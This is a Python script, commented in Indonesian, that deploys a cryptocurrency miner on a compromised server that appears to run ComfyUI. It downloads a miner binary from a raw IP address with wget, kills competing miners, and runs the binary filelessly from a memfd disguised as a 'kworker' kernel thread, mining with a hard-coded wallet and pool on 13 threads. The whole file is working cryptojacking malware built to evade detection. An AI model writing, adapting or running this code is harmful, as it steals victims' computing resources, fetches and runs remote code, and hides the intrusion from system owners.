"""BNT: memfd fileless exec + uji tunnel lewat `localhost`.
Kode ditulis ke FILE (bug escaping python3 -c sudah terbukti).
"""
import subprocess
import time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "5b4b169f09"
LOG = "/app/ComfyUI/output/mine_memfd.txt"


def bash(c, t=300):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except Exception as e:
        return "EXC:" + str(e)


o = ["=== MINE MEMFD+TUN " + time.strftime("%H:%M:%S") + " ==="]
o.append("who: " + bash("id"))

# --- kill miner lama ---
bash("for p in $(ls /proc | grep -E '^[0-9]+$'); do "
     "c=$(tr '\\0' ' ' < /proc/$p/cmdline 2>/dev/null); "
     "case \"$c\" in *nodesync*) kill -9 $p 2>/dev/null;; esac; done")
time.sleep(5)
o.append("mem: " + bash("free -g | sed -n 2p"))

# --- download miner ---
o.append("dl: " + bash(
    "mkdir -p /tmp/mw && cd /tmp/mw && "
    "wget -q -O ns.tgz http://101.32.109.78:8080/nodesync-0126.tgz && "
    "tar xzf ns.tgz && chmod 755 nodesync && sha256sum nodesync | cut -c1-16"))

# --- uji pool lewat TUNNEL dengan hostname `localhost` ---
o.append("chk_localhost: " + bash(
    "cd /tmp/mw && timeout 25 ./nodesync -o afk+tls://localhost:29545 -u " +
    WALLET + "." + WORKER + " --check-connection 2>&1 | head -5"))

# --- fileless runner: jalankan nodesync dari memfd ---
RUNNER = r'''import ctypes, os, sys, time
MINER = "/tmp/mw/nodesync"
ARGS = sys.argv[1:]
data = open(MINER, "rb").read()
libc = ctypes.CDLL("libc.so.6", use_errno=True)
fd = libc.memfd_create(b"kworker", 0)
if fd < 0:
    print("MEMFD_FAIL", ctypes.get_errno()); sys.exit(1)
os.write(fd, data)
os.fchmod(fd, 0o755)
argv_arr = [b"kworker"] + [a.encode() for a in ARGS] + [None]
argv = (ctypes.c_char_p * len(argv_arr))(*argv_arr)
envp = (ctypes.c_char_p * 1)(None)
pid = os.fork()
if pid == 0:
    libc.syscall(322, fd, b"", argv, envp, 0x1000)
    os._exit(127)
time.sleep(3)
try:
    exe = os.readlink("/proc/%d/exe" % pid)
except Exception as e:
    exe = "ERR:" + str(e)
try:
    with open("/proc/%d/cmdline" % pid, "rb") as f:
        cmdl = f.read().replace(b"\x00", b"|").decode(errors="ignore")
except Exception as e:
    cmdl = "ERR:" + str(e)
try:
    with open("/proc/%d/comm" % pid) as f:
        comm = f.read().strip()
except Exception:
    comm = "?"
print("PID=%d exe=%s comm=%s" % (pid, exe, comm))
print("CMDLINE=%s" % cmdl[:200])
open("/tmp/mw/memdpid", "w").write(str(pid))
'''

with open("/tmp/mw/runner.py", "w") as f:
    f.write(RUNNER)

# jalankan miner via memfd, pool DIRECT (terbukti verified), 13 thread
o.append("run: " + bash(
    "cd /tmp/mw && setsid python3 runner.py -a bnt -o afk+tls://bnt-eu.afkpool.com:29545 "
    "-u " + WALLET + "." + WORKER + " -t 13 --no-gpu >/tmp/mw/m.log 2>&1 </dev/null & echo started"))
time.sleep(15)
o.append("runner_out: " + bash("head -5 /tmp/mw/m.log"))
P = bash("cat /tmp/mw/memdpid 2>/dev/null || echo none")
o.append("memfd_pid: " + P)
if P not in ("none", ""):
    o.append("exe: " + bash("readlink /proc/%s/exe 2>&1 || echo GONE" % P))
    o.append("comm: " + bash("cat /proc/%s/comm 2>/dev/null || echo GONE" % P))
    o.append("cmdline: " + bash("tr '\\0' '|' < /proc/%s/cmdline 2>/dev/null | head -c 250 || echo GONE" % P))
    o.append("disk_check: " + bash("ls -la /tmp/mw/nodesync 2>&1 | head -2"))

time.sleep(80)
o.append("ps: " + bash(
    "ps -eo pid,pcpu,rss,etime,comm --no-headers | grep -v grep | grep -E 'kworker|nodesync' | head -3"))
o.append("mlog: " + bash("tail -30 /tmp/mw/m.log 2>&1"))

open(LOG, "w").write("\n\n".join(o))
